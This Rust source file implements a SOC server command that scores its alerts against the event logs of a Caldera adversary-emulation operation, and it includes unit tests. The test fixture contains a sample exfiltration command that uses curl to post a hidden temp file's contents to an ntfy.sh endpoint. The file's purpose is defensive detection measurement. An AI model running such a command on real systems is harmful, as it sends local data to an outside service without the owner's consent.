//! `soc-server harness caldera`: scores the alerts this server raised
//! during a Caldera operation against the operation's event logs.
//!
//! The server has the alerts but not the events behind them, so a step is
//! credited when an alert's evidence runs the step's own command. An alert
//! that only shares the step's host and time is reported as ambiguous, not as
//! a detection. (Process-lineage labels, which tie by what a step started
//! rather than by its text, need the events; replays have them.)

use std::path::{Path, PathBuf};

use anyhow::Context;
use soc_detect::AlertHistory;
use soc_harness::report::{Source, markdown};
use soc_harness::{Campaign, Context as Truth, Detection, Operation, Options, score};
use soc_notify::Severity;

use crate::Config;

#[derive(Debug, Default)]
pub struct Args {
    /// The operation's event logs, downloaded from Caldera.
    pub event_logs: PathBuf,
    /// An alert history file instead of the server's own.
    pub alerts: Option<PathBuf>,
    pub skew_secs: Option<i64>,
    pub tail_mins: Option<i64>,
    pub min_severity: Option<Severity>,
    /// Also write the scorecard as JSON here.
    pub json: Option<PathBuf>,
}

pub fn parse_severity(s: &str) -> anyhow::Result<Severity> {
    Ok(match s.to_ascii_lowercase().as_str() {
        "info" | "informational" => Severity::Info,
        "low" => Severity::Low,
        "medium" => Severity::Medium,
        "high" => Severity::High,
        "critical" => Severity::Critical,
        other => anyhow::bail!("unknown severity {other}: use info, low, medium, high or critical"),
    })
}

/// Every alert in a history file and in its rotated copy.
fn read_alerts(path: &Path) -> anyhow::Result<Vec<Detection>> {
    let mut out = Vec::new();
    for p in [path.with_extension("jsonl.1"), path.to_path_buf()] {
        let entries = AlertHistory::open(&p)
            .recent(usize::MAX, None)
            .with_context(|| format!("reading {}", p.display()))?;
        out.extend(entries.iter().map(|e| Detection::from_alert(&e.alert)));
    }
    Ok(out)
}

/// The scorecard as Markdown (and as JSON in `args.json`).
pub fn caldera(cfg: &Config, args: &Args) -> anyhow::Result<String> {
    let text = std::fs::read_to_string(&args.event_logs)
        .with_context(|| format!("reading {}", args.event_logs.display()))?;
    let op = Operation::from_event_logs(&text)
        .map_err(anyhow::Error::msg)
        .with_context(|| format!("reading {}", args.event_logs.display()))?;
    anyhow::ensure!(
        !op.steps.is_empty(),
        "{} has no steps with a time; is it the operation's event logs?",
        args.event_logs.display()
    );
    let history = args
        .alerts
        .clone()
        .unwrap_or_else(|| cfg.data_dir.join("alert_history.jsonl"));
    anyhow::ensure!(
        history.exists(),
        "no alert history at {}; pass --alerts or --config",
        history.display()
    );
    let mut opts = Options::default();
    if let Some(s) = args.skew_secs {
        anyhow::ensure!((0..=3600).contains(&s), "--skew is 0 to 3600 seconds");
        opts.skew = chrono::Duration::seconds(s);
    }
    if let Some(m) = args.tail_mins {
        anyhow::ensure!((0..=1440).contains(&m), "--tail is 0 to 1440 minutes");
        opts.tail = chrono::Duration::minutes(m);
    }
    if let Some(s) = args.min_severity {
        opts.min_severity = s;
    }
    let card = score(
        &Campaign::single(op),
        read_alerts(&history)?,
        &opts,
        &Truth::default(),
    );
    if let Some(p) = &args.json {
        std::fs::write(p, serde_json::to_string_pretty(&card)?)
            .with_context(|| format!("writing {}", p.display()))?;
    }
    // What each technique's steps found, for the coverage view (ADR 0035).
    let source = format!(
        "caldera:{}",
        card.operations
            .first()
            .and_then(|o| o.name.clone())
            .unwrap_or_else(|| "operation".into())
    );
    record_replay(cfg, &source, &card)?;
    Ok(format!(
        "# Caldera operation scorecard / Caldera 演練評分\n\n{}",
        markdown(&card, Source::Live)
    ))
}

/// Records a scorecard's per-technique result in the data folder, where the
/// coverage view reads it ("tested by replay", ADR 0035).
pub fn record_replay(
    cfg: &Config,
    source: &str,
    card: &soc_harness::Scorecard,
) -> anyhow::Result<()> {
    let path = cfg.data_dir.join(crate::COVERAGE_REPLAYS);
    soc_coverage::record_replays(
        &path,
        source,
        chrono::Utc::now(),
        &card.techniques(),
        soc_coverage::Matrix::bundled(),
    )
    .with_context(|| format!("writing {}", path.display()))?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use soc_detect::HistoryEntry;
    use soc_notify::Alert;

    fn t(s: &str) -> chrono::DateTime<chrono::Utc> {
        chrono::DateTime::parse_from_rfc3339(s).unwrap().to_utc()
    }

    fn alert(id: &str, fired: &str, time: &str, cmd: &str) -> Alert {
        Alert {
            id: id.into(),
            rule_id: "r1".into(),
            rule_name: "Command Sends Data to a Notification or Webhook Service".into(),
            severity: Severity::High,
            description: None,
            fired_at: t(fired),
            window_from: t("2026-12-02T03:00:00Z"),
            window_to: t("2026-12-02T03:05:00Z"),
            row_count: 1,
            truncated: false,
            columns: ["time", "device_hostname", "message"]
                .map(String::from)
                .to_vec(),
            rows: vec![vec![time.into(), "web01".into(), cmd.into()]],
            sql: String::new(),
            ..Default::default()
        }
    }

    fn entry(a: Alert) -> HistoryEntry {
        HistoryEntry {
            alert: a,
            deliveries: vec![],
        }
    }

    /// A one-step operation: `curl -s -d@/tmp/.r https://ntfy.sh/x7q` on web01.
    const LOGS: &str = r#"[{"command": "curl -s -d@/tmp/.r https://ntfy.sh/x7q", "status": 0,
                 "delegated_timestamp": "2026-12-02T03:02:02Z",
                 "finished_timestamp": "2026-12-02T03:02:04Z",
                 "agent_metadata": {"host": "web01"},
                 "attack_metadata": {"tactic": "exfiltration", "technique_id": "T1567.004"}}]"#;

    fn config(dir: &Path) -> Config {
        Config::from_toml(&format!("data_dir = {:?}", dir.display().to_string())).unwrap()
    }

    #[test]
    fn scores_the_servers_alert_history() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = config(dir.path());
        // One alert in the rotated file, one in the current one.
        AlertHistory::open(dir.path().join("alert_history.jsonl.1"))
            .append(&entry(alert(
                "a1",
                "2026-12-02T03:07:00Z",
                "2026-12-02T03:02:03Z",
                "curl -s -d@/tmp/.r https://ntfy.sh/x7q",
            )))
            .unwrap();
        AlertHistory::open(dir.path().join("alert_history.jsonl"))
            .append(&entry(alert(
                "a2",
                "2026-12-02T09:00:00Z",
                "2026-12-02T08:59:00Z",
                "curl https://ntfy.sh/other",
            )))
            .unwrap();
        let logs = dir.path().join("ops.json");
        std::fs::write(&logs, LOGS).unwrap();
        let json = dir.path().join("card.json");
        let md = caldera(
            &cfg,
            &Args {
                event_logs: logs.clone(),
                json: Some(json.clone()),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(
            md.contains(
                "| Detected / 已偵測 | **1** (0 by labelled event / 依標註事件, 1 by command"
            ),
            "{md}"
        );
        assert!(md.contains("after 4 min 56 s"), "{md}");
        // The later alert is outside the run and its tail.
        assert!(
            md.contains(
                "| Alerts during a run tied to no step / 演練期間未對應任何步驟的告警 | 0 |"
            ),
            "{md}"
        );
        let card: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&json).unwrap()).unwrap();
        let tie = &card["operations"][0]["steps"][0]["ties"][0];
        assert_eq!(tie["strength"], "command");
        assert_eq!(tie["latency_secs"], 296);
        // The coverage view learns that T1567.004 was tested and detected.
        let replays = soc_coverage::read_replays(&dir.path().join(crate::COVERAGE_REPLAYS));
        let r = &replays["T1567.004"];
        assert_eq!((r.steps, r.detected), (1, 1));
        assert!(r.source.starts_with("caldera:"), "{}", r.source);

        let err = caldera(
            &cfg,
            &Args {
                event_logs: logs,
                alerts: Some(dir.path().join("missing.jsonl")),
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(err.to_string().contains("no alert history"), "{err}");
        assert!(parse_severity("bogus").is_err());
        assert_eq!(parse_severity("Informational").unwrap(), Severity::Info);
    }

    /// An alert on the step's host at the step's time, about another command,
    /// is not a detection: it is reported as ambiguous.
    #[test]
    fn an_alert_that_only_coincides_with_a_step_is_ambiguous_not_a_detection() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = config(dir.path());
        AlertHistory::open(dir.path().join("alert_history.jsonl"))
            .append(&entry(alert(
                "a1",
                "2026-12-02T03:07:00Z",
                "2026-12-02T03:02:03Z",
                "rsync -a /srv/backup /mnt/offsite",
            )))
            .unwrap();
        let logs = dir.path().join("ops.json");
        std::fs::write(&logs, LOGS).unwrap();
        let md = caldera(
            &cfg,
            &Args {
                event_logs: logs,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(md.contains("| Detected / 已偵測 | **0** "), "{md}");
        assert!(
            md.contains("同主機同時間的告警，無證據連到該步驟） | 1 |"),
            "{md}"
        );
        assert!(md.contains("ambiguous (host and time)"), "{md}");
    }
}
